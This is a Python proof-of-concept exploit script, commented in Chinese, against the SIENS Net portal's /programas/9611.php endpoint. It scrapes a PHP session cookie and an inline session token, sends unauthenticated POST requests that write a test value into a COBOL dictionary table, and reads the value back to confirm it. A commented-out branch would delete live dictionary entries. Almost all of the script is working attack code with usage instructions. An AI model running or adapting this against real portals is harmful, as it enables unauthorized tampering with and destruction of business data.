#!/usr/bin/env python3
# SIENS Net 门户 /programas/9611.php 未授权 COBOL 字典写入/删除
# 用法: python3 siens_9611_dict_write.py https://portal.example.com
import sys, http.client, ssl, re, urllib.parse

BASE = sys.argv[1] if len(sys.argv) > 1 else "https://portal.example.com"
host = BASE.split("://", 1)[1].split("/")[0]
ctx = ssl._create_unverified_context()

def req(path, body=None, cookie=None):
    c = http.client.HTTPSConnection(host, 443, context=ctx, timeout=20)
    hdr = {"User-Agent": "Mozilla/5.0", "Host": host}
    if cookie: hdr["Cookie"] = cookie
    if body is not None: hdr["Content-Type"] = "application/x-www-form-urlencoded"
    c.request("POST" if body is not None else "GET", path, body=body, headers=hdr)
    r = c.getresponse(); data = r.read(); sc = r.getheader("Set-Cookie") or ""
    c.close(); return r.status, data, sc

# 1) 成对取 Cookie + 内联 sessao（必须同一次 GET）
st, body, sc = req("/index.php")
m = re.search(rb'var\s+sessao\s*=\s*"([^"]+)"', body)
if not m:
    print("[!] 未找到内联 var sessao，判型不符"); sys.exit(1)
sid = m.group(1).decode()
php = re.search(r'PHPSESSID=([^;]+)', sc)
cookie = "PHPSESSID=" + php.group(1) if php else ""

def post(fields):
    return req("/programas/9611.php", urllib.parse.urlencode(fields), cookie)

# 2) 读维护表单 txt_processo=02
st, d, _ = post({"idPopup":"1","txt_processo":"02","txt_situacao":"002",
                 "txt_situacao_descr":"","popup":"S","mostraTitulo":"N","sessao":sid})
print("[2] FORM    %d / %dB  has_txt15=%s" % (st, len(d), b'txt_15_' in d))

# 3) 未授权写入 txt_processo=03
st, d, _ = post({"idPopup":"1","txt_processo":"03","txt_situacao":"002",
    "txt_situacao_descr":"TESTE_WRITE_XYZ","value_complemento_cabecalho_padrao":"1",
    "txt_15_blq_extrato_impresso":"N","txt_15_blq_troca_bem":"N",
    "txt_15_blq_extrato_online":"N","txt_15_qt_max_dias_na_fase":"00000",
    "txt_15_prox_fase":"00000","txt_15_qt_min_dd_pcl_atraso":"00000",
    "txt_15_usu_lib_situacao_01":"0888888","sessao":sid})
mm = re.search(rb'Situa..o \(\d+\) [^<]{0,40}', d)
print("[3] WRITE   %d / %dB  %s" % (st, len(d), mm.group(0) if mm else b'(no marker)'))

# 4) 回读确认（应返回刚才提交的值）
st, d, _ = post({"idPopup":"1","txt_processo":"02","txt_situacao":"002",
                 "txt_situacao_descr":"","popup":"S","mostraTitulo":"N","sessao":sid})
v = re.search(rb'name="txt_situacao_descr" value="([^"]*)"', d)
print("[4] READBACK %d / %dB  value=%s" % (st, len(d), v.group(1) if v else b'?'))

# 5) 删除分支 txt_processo=04（会真实删除业务字典项，默认注释）
# st, d, _ = post({"idPopup":"1","txt_processo":"04","txt_situacao":"001","sessao":sid})
# print("[5] DELETE  %d / %dB  %s" % (st, len(d), d[-200:]))